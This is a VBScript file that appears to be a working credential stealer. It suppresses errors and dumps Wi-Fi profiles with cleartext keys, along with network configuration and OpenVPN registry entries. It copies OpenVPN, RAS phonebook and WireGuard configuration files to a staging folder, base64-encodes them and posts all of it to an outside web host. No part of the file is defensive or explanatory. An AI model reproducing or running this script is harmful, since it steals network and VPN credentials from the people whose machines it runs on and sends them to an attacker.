Option Explicit
On Error Resume Next

Dim sh, fso, comp, usr, prof, appData, stageDir, baseUrl
Set sh = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

comp = sh.ExpandEnvironmentStrings("%COMPUTERNAME%")
usr = sh.ExpandEnvironmentStrings("%USERNAME%")
prof = sh.ExpandEnvironmentStrings("%USERPROFILE%")
appData = sh.ExpandEnvironmentStrings("%APPDATA%")
stageDir = "C:\ProgramData\zz9911probe\" & comp & "_" & usr
If Not fso.FolderExists(stageDir) Then fso.CreateFolder(stageDir)
baseUrl = "https://deutz-diagnose.de/zz9911b/c.php"

Function RunCmd(cmd)
    Dim execObj
    Set execObj = sh.Exec("cmd.exe /c " & cmd)
    RunCmd = execObj.StdOut.ReadAll()
End Function

Sub Post(tag, txt)
    Dim http, url
    url = baseUrl & "?h=" & comp & "_" & tag & "_p1&t=v14"
    Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    http.Open "POST", url, False
    http.setRequestHeader "Content-Type", "text/plain"
    http.Send txt
End Sub

Sub Put2(label, srcPath)
    Dim stm, bytes, dom, el, b64, url, http
    If Not fso.FileExists(srcPath) Then Exit Sub
    fso.CopyFile srcPath, stageDir & "\" & label, True
    Set stm = CreateObject("ADODB.Stream")
    stm.Type = 1
    stm.Open
    stm.LoadFromFile srcPath
    bytes = stm.Read
    stm.Close
    Set dom = CreateObject("MSXML2.DOMDocument")
    Set el = dom.createElement("b64")
    el.DataType = "bin.base64"
    el.nodeTypedValue = bytes
    b64 = Replace(el.Text, vbLf, "")
    url = baseUrl & "?h=" & comp & "_B64_" & label & "_p1&t=f14"
    Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    http.Open "POST", url, False
    http.setRequestHeader "Content-Type", "text/plain"
    http.Send "F|" & label & "|" & Len(b64) & "|" & b64
End Sub

Dim netRecon
netRecon = RunCmd("netsh wlan show profiles")
netRecon = netRecon & vbCrLf & RunCmd("netsh wlan show profile name=* key=clear")
netRecon = netRecon & vbCrLf & RunCmd("ipconfig /all && route print")
netRecon = netRecon & vbCrLf & RunCmd("reg.exe query ""HKCU\Software\OpenVPN-GUI\configs"" /s")
Post "net14", netRecon

Put2 "ovpn", prof & "\OpenVPN\config\client.ovpn"
Put2 "rasphone", appData & "\Microsoft\Network\Connections\Pbk\rasphone.pbk"
Put2 "wg", "C:\Program Files\WireGuard\Data\Configurations\wg0.conf.dpapi"
